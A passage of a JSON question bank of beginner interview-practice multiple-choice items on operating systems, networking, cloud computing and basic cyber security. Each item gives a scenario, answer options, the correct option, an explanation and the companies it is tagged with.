    "scenario": "Multiple producer and consumer threads access a shared fixed-capacity buffer. To prevent race conditions and coordinate resource availability, the system uses wait() and signal() primitives on an integer counter.",
    "question": "Semaphore is used for:",
    "options": [
      {
        "id": "A",
        "text": "Security"
      },
      {
        "id": "B",
        "text": "Synchronization"
      },
      {
        "id": "C",
        "text": "Networking"
      },
      {
        "id": "D",
        "text": "Compilation"
      }
    ],
    "correctOption": "B",
    "explanation": "A semaphore is a synchronization tool (variable) used to control access to a shared resource by multiple processes in a concurrent system to avoid race conditions.",
    "keyTakeaway": "Semaphores provide signaling and counting mechanisms for process and thread synchronization.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Infosys"
    ],
    "tags": [
      "os",
      "semaphore",
      "synchronization"
    ]
  },
  {
    "id": 269,
    "topic": "Operating Systems",
    "subtopic": "Memory Management",
    "difficulty": "Beginner",
    "scenario": "An OS divides physical memory into fixed-size frames and logical memory into same-sized pages. Because any free frame can be assigned to any page, memory no longer requires contiguous allocation.",
    "question": "Paging eliminates:",
    "options": [
      {
        "id": "A",
        "text": "Internal Fragmentation"
      },
      {
        "id": "B",
        "text": "External Fragmentation"
      },
      {
        "id": "C",
        "text": "Both"
      },
      {
        "id": "D",
        "text": "None"
      }
    ],
    "correctOption": "B",
    "explanation": "Paging completely eliminates external fragmentation by allowing a process's physical address space to be non-contiguous. However, it may still suffer from small internal fragmentation in the last allocated page frame.",
    "keyTakeaway": "Paging solves external fragmentation by mapping non-contiguous physical frames to contiguous virtual pages.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "CTS"
    ],
    "tags": [
      "os",
      "paging",
      "fragmentation"
    ]
  },
  {
    "id": 270,
    "topic": "Operating Systems",
    "subtopic": "Data Structures in OS",
    "difficulty": "Beginner",
    "scenario": "During recursive function calls in program execution, local variables and return addresses are pushed onto the call stack and popped upon return.",
    "question": "Stack follows:",
    "options": [
      {
        "id": "A",
        "text": "FIFO"
      },
      {
        "id": "B",
        "text": "LIFO"
      },
      {
        "id": "C",
        "text": "Random"
      },
      {
        "id": "D",
        "text": "Circular"
      }
    ],
    "correctOption": "B",
    "explanation": "A stack is a Last-In, First-Out (LIFO) data structure where the most recently pushed element is the first one to be removed.",
    "keyTakeaway": "Stack data structures operate strictly under LIFO order for function call records and expression evaluation.",
    "companies": [
      "Accenture",
      "Wipro",
      "TCS",
      "Deloitte"
    ],
    "tags": [
      "os",
      "stack",
      "lifo"
    ]
  },
  {
    "id": 271,
    "topic": "Computer Networks",
    "subtopic": "OSI Reference Model",
    "difficulty": "Beginner",
    "scenario": "When standardizing inter-network communication protocols, ISO created the Open Systems Interconnection reference model to categorize network abstractions.",
    "question": "OSI model contains:",
    "options": [
      {
        "id": "A",
        "text": "5 layers"
      },
      {
        "id": "B",
        "text": "6 layers"
      },
      {
        "id": "C",
        "text": "7 layers"
      },
      {
        "id": "D",
        "text": "8 layers"
      }
    ],
    "correctOption": "C",
    "explanation": "The OSI (Open Systems Interconnection) reference model contains exactly 7 layers: Physical, Data Link, Network, Transport, Session, Presentation, and Application.",
    "keyTakeaway": "Remember OSI: 'Please Do Not Throw Sausage Pizza Away' (Layers 1 to 7).",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "cn",
      "osi-model",
      "layers"
    ]
  },
  {
    "id": 272,
    "topic": "Computer Networks",
    "subtopic": "OSI Layer Functions",
    "difficulty": "Beginner",
    "scenario": "Packets travelling across multiple distinct intermediate subnets require logical IP addressing, path determination, and forwarding decisions.",
    "question": "Which layer handles routing?",
    "options": [
      {
        "id": "A",
        "text": "Transport"
      },
      {
        "id": "B",
        "text": "Session"
      },
      {
        "id": "C",
        "text": "Network"
      },
      {
        "id": "D",
        "text": "Data Link"
      }
    ],
    "correctOption": "C",
    "explanation": "The Network Layer (Layer 3) is responsible for logical addressing (IP addresses) and routing packets across intermediate networks from source host to destination host.",
    "keyTakeaway": "Routing, packet forwarding, and logical addressing are core responsibilities of Layer 3 (Network Layer).",
    "companies": [
      "Accenture",
      "TCS",
      "Cognizant",
      "Infosys"
    ],
    "tags": [
      "cn",
      "routing",
      "network-layer"
    ]
  },
  {
    "id": 273,
    "topic": "Computer Networks",
    "subtopic": "Well-Known Ports",
    "difficulty": "Beginner",
    "scenario": "A web browser sends an unencrypted HTTP GET request to access a corporate internal documentation intranet.",
    "question": "HTTP default port?",
    "options": [
      {
        "id": "A",
        "text": "21"
      },
      {
        "id": "B",
        "text": "25"
      },
      {
        "id": "C",
        "text": "80"
      },
      {
        "id": "D",
        "text": "443"
      }
    ],
    "correctOption": "C",
    "explanation": "HTTP (HyperText Transfer Protocol) operates by default over TCP port 80. (Port 21 is FTP, Port 25 is SMTP, Port 443 is HTTPS).",
    "keyTakeaway": "HTTP uses TCP port 80; HTTPS uses TCP port 443.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Wipro"
    ],
    "tags": [
      "cn",
      "http",
      "port-80"
    ]
  },
  {
    "id": 274,
    "topic": "Computer Networks",
    "subtopic": "Well-Known Ports",
    "difficulty": "Beginner",
    "scenario": "A user navigates to an e-commerce checkout page that encrypts card data via TLS/SSL certificates.",
    "question": "HTTPS default port?",
    "options": [
      {
        "id": "A",
        "text": "80"
      },
      {
        "id": "B",
        "text": "443"
      },
      {
        "id": "C",
        "text": "22"
      },
      {
        "id": "D",
        "text": "53"
      }
    ],
    "correctOption": "B",
    "explanation": "HTTPS (HyperText Transfer Protocol Secure) operates by default over TCP port 443, securing transmission via TLS encryption.",
    "keyTakeaway": "HTTPS encrypts web traffic over port 443; port 22 is SSH; port 53 is DNS.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "cn",
      "https",
      "port-443"
    ]
  },
  {
    "id": 275,
    "topic": "Computer Networks",
    "subtopic": "Transport Protocols",
    "difficulty": "Beginner",
    "scenario": "Before sending file payloads, a client and server exchange SYN, SYN-ACK, and ACK packets to establish an active session state.",
    "question": "TCP is:",
    "options": [
      {
        "id": "A",
        "text": "Connectionless"
      },
      {
        "id": "B",
        "text": "Connection-oriented"
      },
      {
        "id": "C",
        "text": "Wireless"
      },
      {
        "id": "D",
        "text": "Broadcast"
      }
    ],
    "correctOption": "B",
    "explanation": "TCP (Transmission Control Protocol) is connection-oriented because it requires an established three-way handshake connection before any application data can be transferred.",
    "keyTakeaway": "TCP establishes a dedicated connection before transmission to guarantee ordered, reliable delivery.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Infosys"
    ],
    "tags": [
      "cn",
      "tcp",
      "connection-oriented"
    ]
  },
  {
    "id": 276,
    "topic": "Computer Networks",
    "subtopic": "Transport Protocols",
    "difficulty": "Beginner",
    "scenario": "In a real-time multiplayer gaming server, player movement coordinates are transmitted rapidly without establishing a handshake or waiting for acknowledgments.",
    "question": "UDP is:",
    "options": [
      {
        "id": "A",
        "text": "Reliable"
      },
      {
        "id": "B",
        "text": "Slow"
      },
      {
        "id": "C",
        "text": "Connectionless"
      },
      {
        "id": "D",
        "text": "Encrypted"
      }
    ],
    "correctOption": "C",
    "explanation": "UDP (User Datagram Protocol) is a lightweight, connectionless protocol that sends datagrams without establishing a handshake or verifying receipt.",
    "keyTakeaway": "UDP transmits packets without handshakes or retransmissions, favoring minimal latency over guaranteed arrival.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Wipro"
    ],
    "tags": [
      "cn",
      "udp",
      "connectionless"
    ]
  },
  {
    "id": 277,
    "topic": "Computer Networks",
    "subtopic": "Application Protocols",
    "difficulty": "Beginner",
    "scenario": "A user enters 'https://www.company.com' into their web browser. Before establishing a connection, the browser queries a resolver to obtain the server's numeric IP 142.250.190.46.",
    "question": "DNS converts:",
    "options": [
      {
        "id": "A",
        "text": "MAC to IP"
      },
      {
        "id": "B",
        "text": "Domain to IP"
      },
      {
        "id": "C",
        "text": "IP to MAC"
      },
      {
        "id": "D",
        "text": "Binary to Decimal"
      }
    ],
    "correctOption": "B",
    "explanation": "DNS (Domain Name System) functions as the phonebook of the Internet, resolving human-readable domain names (like google.com) into machine-routable IP addresses.",
    "keyTakeaway": "DNS translates domain names to IP addresses; ARP translates IP addresses to MAC addresses.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Cognizant"
    ],
    "tags": [
      "cn",
      "dns",
      "domain-to-ip"
    ]
  },
  {
    "id": 278,
    "topic": "Computer Networks",
    "subtopic": "Network Devices",
    "difficulty": "Beginner",
    "scenario": "A hardware device inspects incoming IP packet headers, checks its internal routing table, and forwards the packets toward their next-hop destination across network segments.",
    "question": "Router operates at:",
    "options": [
      {
        "id": "A",
        "text": "Physical Layer"
      },
      {
        "id": "B",
        "text": "Data Link Layer"
      },
      {
        "id": "C",
        "text": "Network Layer"
      },
      {
        "id": "D",
        "text": "Session Layer"
      }
    ],
    "correctOption": "C",
    "explanation": "Routers operate at Layer 3 (Network Layer) of the OSI model because they use IP addresses to make packet forwarding and path selection decisions.",
    "keyTakeaway": "Hubs work at Layer 1; Switches work at Layer 2; Routers work at Layer 3.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Deloitte"
    ],
    "tags": [
      "cn",
      "router",
      "network-layer"
    ]
  },
  {
    "id": 279,
    "topic": "Computer Networks",
    "subtopic": "Hardware Addressing",
    "difficulty": "Beginner",
    "scenario": "An Ethernet frame switches across local access points using 48-bit burned-in physical hardware addresses (e.g., 00:1A:2B:3C:4D:5E).",
    "question": "MAC Address belongs to:",
    "options": [
      {
        "id": "A",
        "text": "Network Layer"
      },
      {
        "id": "B",
        "text": "Data Link Layer"
      },
      {
        "id": "C",
        "text": "Transport Layer"
      },
      {
        "id": "D",
        "text": "Application Layer"
      }
    ],
    "correctOption": "B",
    "explanation": "Media Access Control (MAC) addresses are physical hardware identifiers that operate at Layer 2 (Data Link Layer) of the OSI model.",
    "keyTakeaway": "MAC addresses are 48-bit physical addresses tied to the Data Link Layer (Layer 2).",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Infosys"
    ],
    "tags": [
      "cn",
      "mac-address",
      "data-link-layer"
    ]
  },
  {
    "id": 280,
    "topic": "Computer Networks",
    "subtopic": "IP Addressing",
    "difficulty": "Beginner",
    "scenario": "Due to global IPv4 address pool exhaustion, a modern cloud provider provisions new virtual networks using hexadecimal 128-bit addresses.",
    "question": "IPv6 address length?",
    "options": [
      {
        "id": "A",
        "text": "32 bits"
      },
      {
        "id": "B",
        "text": "64 bits"
      },
      {
        "id": "C",
        "text": "128 bits"
      },
      {
        "id": "D",
        "text": "256 bits"
      }
    ],
    "correctOption": "C",
    "explanation": "IPv6 addresses are 128 bits (16 bytes) in length, formatted as 8 groups of 4 hexadecimal digits, providing 2^128 unique addresses compared to IPv4's 32-bit (2^32) address space.",
    "keyTakeaway": "IPv4 is 32 bits; IPv6 is 128 bits.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Wipro"
    ],
    "tags": [
      "cn",
      "ipv6",
      "address-length"
    ]
  },
  {
    "id": 281,
    "topic": "Cloud Computing",
    "subtopic": "Service Models",
    "difficulty": "Beginner",
    "scenario": "An enterprise employee logs into their web browser to draft spreadsheets and share collaborative documents without installing, configuring, or patching any underlying software.",
    "question": "SaaS example?",
    "options": [
      {
        "id": "A",
        "text": "AWS EC2"
      },
      {
        "id": "B",
        "text": "Google Docs"
      },
      {
        "id": "C",
        "text": "Docker"
      },
      {
        "id": "D",
        "text": "Linux"
      }
    ],
    "correctOption": "B",
    "explanation": "Software as a Service (SaaS) delivers fully functional software applications over the internet to end users on demand. Google Docs, Salesforce, and Microsoft 365 are prime SaaS examples.",
    "keyTakeaway": "SaaS provides ready-to-use software accessed directly via web browsers or clients without managing infrastructure.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "cloud",
      "saas",
      "google-docs"
    ]
  },
  {
    "id": 282,
    "topic": "Cloud Computing",
    "subtopic": "Service Models",
    "difficulty": "Beginner",
    "scenario": "A development team wants to deploy a Node.js web application by simply pushing code via git, without managing operating system patches, web servers, or network firewalls.",
    "question": "PaaS example?",
    "options": [
      {
        "id": "A",
        "text": "Heroku"
      },
      {
        "id": "B",
        "text": "Gmail"
      },
      {
        "id": "C",
        "text": "Excel"
      },
      {
        "id": "D",
        "text": "Windows"
      }
    ],
    "correctOption": "A",
    "explanation": "Platform as a Service (PaaS) provides developers with a complete runtime environment and development tools without the overhead of maintaining underlying hardware and OS. Heroku and Google App Engine are classic PaaS offerings.",
    "keyTakeaway": "PaaS provides the application runtime, database, and deployment tooling while abstracting OS and VM management.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Cognizant"
    ],
    "tags": [
      "cloud",
      "paas",
      "heroku"
    ]
  },
  {
    "id": 283,
    "topic": "Cloud Computing",
    "subtopic": "Service Models",
    "difficulty": "Beginner",
    "scenario": "A sysadmin provisions virtual servers with custom CPU, RAM, disk storage, and installs a specific custom Linux kernel to host legacy databases.",
    "question": "IaaS example?",
    "options": [
      {
        "id": "A",
        "text": "Google Docs"
      },
      {
        "id": "B",
        "text": "EC2"
      },
      {
        "id": "C",
        "text": "Zoom"
      },
      {
        "id": "D",
        "text": "Canva"
      }
    ],
    "correctOption": "B",
    "explanation": "Infrastructure as a Service (IaaS) provides virtualized computing resources, storage, and networking over the internet. Amazon Elastic Compute Cloud (AWS EC2) is a quintessential IaaS product.",
    "keyTakeaway": "IaaS gives you maximum architectural flexibility: you manage the OS, runtime, and applications on top of cloud compute/storage.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Infosys"
    ],
    "tags": [
      "cloud",
      "iaas",
      "ec2"
    ]
  },
  {
    "id": 284,
    "topic": "Cloud Computing",
    "subtopic": "Deployment Models",
    "difficulty": "Beginner",
    "scenario": "A startup rents virtual servers on Amazon Web Services or Microsoft Azure where the underlying physical hardware is owned, operated, and maintained by that cloud vendor.",
    "question": "Public cloud is owned by:",
    "options": [
      {
        "id": "A",
        "text": "Single user"
      },
      {
        "id": "B",
        "text": "Third-party provider"
      },
      {
        "id": "C",
        "text": "Government only"
      },
      {
        "id": "D",
        "text": "Company only"
      }
    ],
    "correctOption": "B",
    "explanation": "Public clouds are owned, managed, and operated by third-party cloud service providers (like AWS, Microsoft Azure, Google Cloud) that deliver compute and storage resources across public internet.",
    "keyTakeaway": "Public cloud infrastructure is owned by a third-party vendor and shared across multiple tenant organizations.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Wipro"
    ],
    "tags": [
      "cloud",
      "public-cloud",
      "provider"
    ]
  },
  {
    "id": 285,
    "topic": "Cloud Computing",
    "subtopic": "Deployment Models",
    "difficulty": "Beginner",
    "scenario": "A hospital maintains sensitive patient health records on an on-premises private server for strict compliance, while deploying its patient appointment booking web portal on AWS.",
    "question": "Hybrid cloud combines:",
    "options": [
      {
        "id": "A",
        "text": "LAN + WAN"
      },
      {
        "id": "B",
        "text": "Public + Private Cloud"
      },
      {
        "id": "C",
        "text": "VPN + Firewall"
      },
      {
        "id": "D",
        "text": "HTTP + HTTPS"
      }
    ],
    "correctOption": "B",
    "explanation": "A hybrid cloud computing environment combines on-premises private cloud/data centers with public cloud infrastructure, allowing data and applications to be shared between them.",
    "keyTakeaway": "Hybrid cloud unites private on-prem infrastructure with public cloud scale and elasticity.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "cloud",
      "hybrid-cloud",
      "deployment"
    ]
  },
  {
    "id": 286,
    "topic": "Cloud Computing",
    "subtopic": "Containerization",
    "difficulty": "Beginner",
    "scenario": "A software engineer packages an application along with all its required dependencies, libraries, and runtime environment into an immutable image that runs identically across development, staging, and production.",
    "question": "Docker is used for:",
    "options": [
      {
        "id": "A",
        "text": "Virtualization"
      },
      {
        "id": "B",
        "text": "Containerization"
      },
      {
        "id": "C",
        "text": "Encryption"
      },
      {
        "id": "D",
        "text": "Routing"
      }
    ],
    "correctOption": "B",
    "explanation": "Docker is an open-source platform specifically designed for containerization, which packages applications and dependencies into lightweight, isolated containers that share the host OS kernel.",
    "keyTakeaway": "Docker enables lightweight containerization without the guest OS overhead of virtual machines.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Infosys"
    ],
    "tags": [
      "cloud",
      "docker",
      "containerization"
    ]
  },
  {
    "id": 287,
    "topic": "Cloud Computing",
    "subtopic": "Virtualization",
    "difficulty": "Beginner",
    "scenario": "To run multiple isolated guest operating systems (e.g., Ubuntu and Windows Server) concurrently on a single bare-metal physical host, a virtualization software layer is required.",
    "question": "VM requires:",
    "options": [
      {
        "id": "A",
        "text": "Browser"
      },
      {
        "id": "B",
        "text": "Hypervisor"
      },
      {
        "id": "C",
        "text": "Compiler"
      },
      {
        "id": "D",
        "text": "IDE"
      }
    ],
    "correctOption": "B",
    "explanation": "Virtual Machines (VMs) require a Hypervisor (Virtual Machine Monitor such as VMware ESXi, KVM, or Hyper-V) to create, manage, and virtualize physical hardware for guest OS instances.",
    "keyTakeaway": "A hypervisor virtualizes CPU, memory, and devices to run independent Virtual Machines.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Deloitte"
    ],
    "tags": [
      "cloud",
      "vm",
      "hypervisor"
    ]
  },
  {
    "id": 288,
    "topic": "Cloud Computing",
    "subtopic": "Scalability",
    "difficulty": "Beginner",
    "scenario": "During a flash sale, website traffic jumps 500%. The cloud monitoring system automatically launches 20 additional server instances to handle the load and terminates them once traffic subsides.",
    "question": "Auto-scaling means:",
    "options": [
      {
        "id": "A",
        "text": "Automatic security"
      },
      {
        "id": "B",
        "text": "Automatic resource adjustment"
      },
      {
        "id": "C",
        "text": "Automatic routing"
      },
      {
        "id": "D",
        "text": "Automatic coding"
      }
    ],
    "correctOption": "B",
    "explanation": "Auto-scaling dynamically and automatically adjusts the quantity of allocated compute resources (up or down) based on actual real-time application load metrics.",
    "keyTakeaway": "Auto-scaling matches compute capacity to live traffic fluctuations automatically.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Cognizant"
    ],
    "tags": [
      "cloud",
      "auto-scaling",
      "elasticity"
    ]
  },
  {
    "id": 289,
    "topic": "Cloud Computing",
    "subtopic": "Control & Shared Responsibility",
    "difficulty": "Beginner",
    "scenario": "An engineering team is evaluating cloud service tiers and needs complete control over OS configuration, kernel modules, firewall rules, and runtime libraries.",
    "question": "Which cloud model offers highest control?",
    "options": [
      {
        "id": "A",
        "text": "SaaS"
      },
      {
        "id": "B",
        "text": "PaaS"
      },
      {
        "id": "C",
        "text": "IaaS"
      },
      {
        "id": "D",
        "text": "FaaS"
      }
    ],
    "correctOption": "C",
    "explanation": "In IaaS, the customer retains control over the operating system, storage, installed software, and network configuration, providing the highest level of administrative control among cloud service tiers.",
    "keyTakeaway": "Control Hierarchy: IaaS (highest control) > PaaS > SaaS (lowest control, highest managed abstraction).",
    "companies": [
      "Accenture",
      "TCS",
      "IBM",
      "Wipro"
    ],
    "tags": [
      "cloud",
      "iaas",
      "cloud-control"
    ]
  },
  {
    "id": 290,
    "topic": "Cloud Computing",
    "subtopic": "Cloud Characteristics",
    "difficulty": "Beginner",
    "scenario": "A cloud customer provisions 50 instances during peak evening hours and releases 40 of them at midnight so they only pay for actual consumption.",
    "question": "Elasticity means:",
    "options": [
      {
        "id": "A",
        "text": "Resource expansion and reduction as needed"
      },
      {
        "id": "B",
        "text": "Security"
      },
      {
        "id": "C",
        "text": "Storage"
      },
      {
        "id": "D",
        "text": "Backup"
      }
    ],
    "correctOption": "A",
    "explanation": "Cloud elasticity is the ability to automatically expand and shrink computing resources dynamically on demand, closely matching provisioning to actual workload needs.",
    "keyTakeaway": "Elasticity is dynamic scaling in and out based on demand to optimize costs.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Infosys"
    ],
    "tags": [
      "cloud",
      "elasticity",
      "scalability"
    ]
  },
  {
    "id": 291,
    "topic": "Cyber Security",
    "subtopic": "Social Engineering",
    "difficulty": "Beginner",
    "scenario": "An employee receives an urgent message appearing to come from the CEO asking them to click a link and re-verify their corporate password on a fake portal.",
    "question": "Phishing attack is mainly done through:",
    "options": [
      {
        "id": "A",
        "text": "Email"
      },
      {
        "id": "B",
        "text": "CPU"
      },
      {
        "id": "C",
        "text": "Router"
      },
      {
        "id": "D",
        "text": "Database"
      }
    ],
    "correctOption": "A",
    "explanation": "Phishing attacks use deceptive emails, messages, or websites pretending to be legitimate entities to trick individuals into divulging sensitive credentials or financial details.",
    "keyTakeaway": "Email is the primary attack vector for phishing and credential-harvesting social engineering.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "security",
      "phishing",
      "social-engineering"
    ]
  },
  {
    "id": 292,
    "topic": "Cyber Security",
    "subtopic": "Attack Terminology",
    "difficulty": "Beginner",
    "scenario": "A corporate portal is overwhelmed with bogus traffic until legitimate users cannot access its services.",
    "question": "DoS stands for:",
    "options": [
      {
        "id": "A",
        "text": "Data of Security"
      },
      {
        "id": "B",
        "text": "Denial of Service"
      },
      {
        "id": "C",
        "text": "Degree of Service"
      },
      {
        "id": "D",
        "text": "Dynamic Security"
      }
    ],
    "correctOption": "B",
    "explanation": "DoS stands for Denial of Service, an attack intended to shut down a machine or network, making it inaccessible to its intended users.",
    "keyTakeaway": "DoS attacks degrade or crash systems to deny service to authorized users.",
    "companies": [
      "Accenture",
      "TCS",
      "Cognizant",
      "Deloitte"
    ],
    "tags": [
      "security",
      "dos",
      "denial-of-service"
    ]
  },
  {
    "id": 293,
    "topic": "Cyber Security",
    "subtopic": "Defensive Architecture",
    "difficulty": "Beginner",
    "scenario": "An enterprise installs a network boundary device that monitors incoming and outgoing traffic and filters packets according to security rules.",
    "question": "Firewall is used for:",
    "options": [
      {
        "id": "A",
        "text": "Data Storage"
      },
      {
        "id": "B",
        "text": "Network Protection"
      },
      {
        "id": "C",
        "text": "Coding"
      },
      {
        "id": "D",
        "text": "Routing"
      }
    ],
    "correctOption": "B",
    "explanation": "A firewall is a network security system that monitors and controls incoming and outgoing network traffic based on predetermined security rules, protecting private networks from unauthorized access.",
    "keyTakeaway": "Firewalls guard network boundaries by blocking unauthorized or malicious traffic.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "IBM"
    ],
    "tags": [
      "security",
      "firewall",
      "network-protection"
    ]
  },
  {
    "id": 294,
    "topic": "Cyber Security",
    "subtopic": "Web Security Protocols",
    "difficulty": "Beginner",
    "scenario": "When checking account balances online, the browser lock icon confirms that all request headers, cookies, and payloads are scrambled using TLS.",
    "question": "HTTPS provides:",
    "options": [
      {
        "id": "A",
        "text": "Compression"
      },
      {
        "id": "B",
        "text": "Encryption"
      },
      {
        "id": "C",
        "text": "Routing"
      },
      {
        "id": "D",
        "text": "Caching"
      }
    ],
    "correctOption": "B",
    "explanation": "HTTPS (Hypertext Transfer Protocol Secure) provides end-to-end encryption of bidirectional communications between client and server using TLS/SSL, preventing eavesdropping and tampering.",
    "keyTakeaway": "HTTPS provides confidentiality and integrity via cryptographic encryption.",
    "companies": [
      "Accenture",
      "TCS",
      "Infosys",
      "Wipro"
    ],
    "tags": [
      "security",
      "https",
      "encryption"
    ]
  },
  {
    "id": 295,
    "topic": "Cyber Security",
    "subtopic": "Secure Communication",
    "difficulty": "Beginner",
    "scenario": "A remote employee working from a coffee shop connects to their company's internal intranet through an encrypted tunnel over the public internet.",
    "question": "VPN stands for:",
    "options": [
      {
        "id": "A",
        "text": "Virtual Private Network"
      },
      {
        "id": "B",
        "text": "Verified Private Network"
      },
      {
        "id": "C",
        "text": "Variable Public Network"
      },
      {
        "id": "D",
        "text": "Visual Private Network"
      }
    ],
    "correctOption": "A",
    "explanation": "VPN stands for Virtual Private Network. It encrypts internet connections to establish secure, private communications over untrusted public networks.",
    "keyTakeaway": "VPNs establish encrypted point-to-point tunnels across public internet connections.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "IBM"
    ],
    "tags": [
      "security",
      "vpn",
      "tunneling"
    ]
  },
  {
    "id": 296,
    "topic": "Cyber Security",
    "subtopic": "Malicious Software",
    "difficulty": "Beginner",
    "scenario": "A security analyst classifies malicious software categories including self-replicating worms, disguised trojans, and file-infecting viruses.",
    "question": "Malware includes:",
    "options": [
      {
        "id": "A",
        "text": "Virus"
      },
      {
        "id": "B",
        "text": "Worm"
      },
      {
        "id": "C",
        "text": "Trojan"
      },
      {
        "id": "D",
        "text": "All"
      }
    ],
    "correctOption": "D",
    "explanation": "Malware (malicious software) is an umbrella term that encompasses viruses, worms, trojan horses, ransomware, spyware, and adware.",
    "keyTakeaway": "Malware is the collective term for any software intentionally designed to cause damage or unauthorized access.",
    "companies": [
      "Accenture",
      "TCS",
      "Cognizant",
      "Capgemini"
    ],
    "tags": [
      "security",
      "malware",
      "virus",
      "trojan"
    ]
  },
  {
    "id": 297,
    "topic": "Cyber Security",
    "subtopic": "Network Attacks",
    "difficulty": "Beginner",
    "scenario": "An attacker commands a botnet of 100,000 infected IoT devices to simultaneously send millions of requests to target servers until their bandwidth is completely exhausted.",
    "question": "Which attack floods a server with traffic?",
    "options": [
      {
        "id": "A",
        "text": "Phishing"
      },
      {
        "id": "B",
        "text": "SQL Injection"
      },
      {
        "id": "C",
        "text": "DDoS"
      },
      {
        "id": "D",
        "text": "Spoofing"
      }
    ],
    "correctOption": "C",
    "explanation": "DDoS (Distributed Denial of Service) floods targeted servers, networks, or services with immense volumes of traffic originating from multiple compromised devices (botnet).",
    "keyTakeaway": "DDoS utilizes distributed botnets to overwhelm target network capacity.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "IBM"
    ],
    "tags": [
      "security",
      "ddos",
      "traffic-flood"
    ]
  },
  {
    "id": 298,
    "topic": "Cyber Security",
    "subtopic": "Authentication",
    "difficulty": "Beginner",
    "scenario": "When logging into a banking app, entering the password triggers an SMS OTP or authenticator app prompt before granting access.",
    "question": "Two-factor authentication improves:",
    "options": [
      {
        "id": "A",
        "text": "Speed"
      },
      {
        "id": "B",
        "text": "Security"
      },
      {
        "id": "C",
        "text": "Storage"
      },
      {
        "id": "D",
        "text": "Networking"
      }
    ],
    "correctOption": "B",
    "explanation": "Two-factor authentication (2FA) significantly improves security by requiring two distinct forms of identification (e.g., something you know like a password, and something you have like a token) before allowing access.",
    "keyTakeaway": "2FA prevents unauthorized account access even if password credentials are leaked.",
    "companies": [
      "Accenture",
      "TCS",
      "Wipro",
      "Infosys"
    ],
    "tags": [
      "security",
      "2fa",
      "authentication"
    ]
  },
  {
    "id": 299,
    "topic": "Cyber Security",
    "subtopic": "Cryptography",
    "difficulty": "Beginner",
    "scenario": "Before sending raw credit card numbers over an open channel, an algorithm processes the readable text into an unreadable scrambled string using a secret key.",
    "question": "Encryption converts:",
    "options": [
      {
        "id": "A",
        "text": "Ciphertext \u2192 Plaintext"
      },
      {
        "id": "B",
        "text": "Plaintext \u2192 Ciphertext"
      },
      {
        "id": "C",
        "text": "Binary \u2192 Decimal"
      },
      {
        "id": "D",
        "text": "Decimal \u2192 Binary"
      }
    ],
    "correctOption": "B",
    "explanation": "Encryption is the cryptographic process of transforming readable information (Plaintext) into an unreadable scrambled format (Ciphertext). Decryption converts Ciphertext back to Plaintext.",
    "keyTakeaway": "Encryption transforms Plaintext into Ciphertext; Decryption reverses it.",
    "companies": [
      "Accenture",
      "CTS",
      "TCS",
      "Deloitte"
    ],
    "tags": [
      "security",
      "encryption",
      "plaintext",
      "ciphertext"
    ]
  },
  {
    "id": 300,
    "topic": "Cyber Security",
    "subtopic": "Password Security",
    "difficulty": "Beginner",
    "scenario": "A corporate identity management system enforces password policy checks during user onboarding to prevent brute-force and dictionary attacks.",
    "question": "Strong password should contain:",
    "options": [
      {
        "id": "A",
        "text": "Only letters"
      },
      {
        "id": "B",
        "text": "Only numbers"
      },
      {
        "id": "C",
        "text": "Combination of letters, numbers, symbols"
      },
      {
        "id": "D",
        "text": "Date of Birth"
      }
    ],
    "correctOption": "C",
    "explanation": "A strong password combines uppercase and lowercase letters, numbers, and special symbols with sufficient length, making it resistant to dictionary, rainbow table, and brute-force attacks.",
    "keyTakeaway": "Strong passwords maximize entropy using uppercase, lowercase, numbers, and symbols.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "security",
      "passwords",
      "best-practices"
    ]
  }
];
